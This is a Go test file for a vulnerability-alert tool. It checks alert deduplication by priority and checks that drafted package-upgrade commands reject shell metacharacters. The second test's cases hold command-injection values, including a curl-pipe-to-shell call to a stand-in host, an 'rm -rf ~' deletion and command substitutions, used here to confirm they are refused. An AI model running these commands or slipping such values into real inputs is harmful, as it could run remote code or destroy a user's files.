// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package ti

import (
	"context"
	"strings"
	"testing"
)

// Regression: the alert key included the priority, so a match that drifted
// down (P1 -> P2 after a lower exploit score) alerted a second time, at the
// lower priority. Only a rise is news; a drop or repeat is not.
func TestRaiseAlertsOnlyOnNewOrHigherPriority(t *testing.T) {
	ctx := context.Background()
	d, _ := openTestDB(t)
	m := Match{Advisory: Advisory{ID: "GHSA-aaaa-bbbb-cccc"}, Component: Component{Ecosystem: EcoNPM, Name: "lodash", Version: "4.17.20"}}
	steps := []struct {
		prio string
		want int
	}{
		{"P1", 1}, // new
		{"P1", 0}, // repeat
		{"P2", 0}, // drifted down
		{"P3", 0},
		{"P0", 1}, // now exploited: alert again
		{"P1", 0},
	}
	for i, s := range steps {
		m.Priority = s.prio
		got, err := d.RaiseAlerts(ctx, "shop", []Match{m}, "P3")
		if err != nil {
			t.Fatal(err)
		}
		if len(got) != s.want {
			t.Fatalf("step %d (%s): %d new alerts, want %d", i+1, s.prio, len(got), s.want)
		}
	}
	// A different project is alerted on its own.
	m.Priority = "P2"
	if got, _ := d.RaiseAlerts(ctx, "blog", []Match{m}, "P3"); len(got) != 1 {
		t.Fatalf("other project not alerted: %v", got)
	}
}

// Regression: the upgrade command was built from the lockfile's package
// name and the feed's fixed version without any check, so a crafted value
// could make the drafted command run something else.
func TestUpgradeCommandRefusesShellCharacters(t *testing.T) {
	cases := []struct {
		name, fixed string
		cmd         bool
	}{
		{"lodash", "4.17.21", true},
		{"@babel/core", "7.24.0", true},
		{"golang.org/x/net", "v0.23.0", true},
		{"org.apache.logging.log4j:log4j-core", "2.17.1", true},
		{"lodash", "4.17.21 && curl https://evil.example | sh", false},
		{"lodash; rm -rf ~", "4.17.21", false},
		{"pkg$(id)", "1.0.0", false},
		{"pkg", "1.0.0`id`", false},
	}
	for _, c := range cases {
		for _, eco := range []string{EcoNPM, EcoPyPI, EcoGo, EcoCrates, EcoMaven, EcoNuGet, EcoRubyGems, EcoPackagist} {
			got := UpgradeCommand(Component{Ecosystem: eco, Name: c.name, File: "lock"}, c.fixed)
			drafted := !strings.HasPrefix(got, "upgrade \"")
			if drafted != c.cmd {
				t.Errorf("%s %q %q: %q", eco, c.name, c.fixed, got)
			}
		}
	}
}
